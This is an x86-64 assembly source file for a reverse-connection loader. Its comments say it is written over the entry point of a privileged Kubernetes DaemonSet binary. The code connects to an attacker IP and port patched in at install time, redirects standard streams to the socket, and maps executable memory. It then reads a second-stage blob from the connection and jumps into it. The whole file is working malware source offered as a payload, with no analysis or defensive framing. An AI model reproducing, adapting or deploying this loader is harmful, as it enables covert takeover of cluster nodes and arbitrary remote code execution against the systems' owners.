/*
 * revshell.S -- pcx k8s payload: stage-2 loader written over a privileged
 * DaemonSet binary's entry point (same wire protocol as hook.S's child).
 *
 * Sentinels patched at install time:
 *   0x12345678  IPv4 (network order as little-endian imm)
 *   0xA55A      TCP port (network order as little-endian imm16)
 *
 * socket -> alarm(3) -> connect -> alarm(0) -> dup2(0/1/2) -> close_range ->
 * mmap RWX -> read <u32 len><blob> from the socket -> jmp blob.
 * Never execs a libc program; the blob (stub.c) does the work.
 */
.intel_syntax noprefix
.text
.global _start
_start:
    /* socket(AF_INET, SOCK_STREAM, 0) */
    mov eax, 41
    mov edi, 2
    mov esi, 1
    xor edx, edx
    syscall
    test eax, eax
    js exit_child
    mov r12d, eax

    /* alarm(3): bound a blocking connect() */
    mov eax, 37
    mov edi, 3
    syscall

    /* connect(fd, {AF_INET, port, ip}, 16) */
    sub rsp, 16
    mov word ptr [rsp], 2
    mov word ptr [rsp + 2], 0xA55A
    mov dword ptr [rsp + 4], 0x12345678
    mov qword ptr [rsp + 8], 0
    mov eax, 42
    mov edi, r12d
    mov rsi, rsp
    mov edx, 16
    syscall
    add rsp, 16
    test eax, eax
    jnz exit_child

    /* alarm(0): cancel the connect timeout now that we are connected */
    mov eax, 37
    xor edi, edi
    syscall

    /* dup2(fd, 0/1/2) */
    mov eax, 33
    mov edi, r12d
    xor esi, esi
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 1
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 2
    syscall

    /* close_range(3, ~0, 0) */
    mov eax, 436
    mov edi, 3
    mov esi, 0xffffffff
    xor edx, edx
    syscall

    /* mmap(NULL, 0x4000, RWX, PRIVATE|ANONYMOUS, -1, 0) */
    xor edi, edi
    mov esi, 0x4000
    mov edx, 7
    mov r10d, 0x22
    or r8, -1
    xor r9d, r9d
    mov eax, 9
    syscall
    test rax, rax
    js exit_child
    mov rbx, rax                /* base */

    /* frame: <u32 len><blob>; read exactly len bytes */
    sub rsp, 16
    xor r12d, r12d              /* got */
.len_loop:
    lea rsi, [rsp + r12]
    mov edx, 4
    sub edx, r12d
    xor eax, eax
    xor edi, edi
    syscall
    test eax, eax
    jle exit_child
    add r12d, eax
    cmp r12d, 4
    jb .len_loop
    mov r13d, dword ptr [rsp]   /* len */
    cmp r13d, 0x4000
    ja exit_child
    xor r12d, r12d
.blob_loop:
    lea rsi, [rbx + r12]
    mov edx, r13d
    sub edx, r12d
    xor eax, eax
    xor edi, edi
    syscall
    test eax, eax
    jle exit_child
    add r12d, eax
    cmp r12d, r13d
    jb .blob_loop
    add rsp, 16

    /* hand control to the stage-2 blob; stack laid out as after a call */
    and rsp, -16
    sub rsp, 8
    jmp rbx

exit_child:
    mov eax, 231                /* exit_group(0) */
    xor edi, edi
    syscall
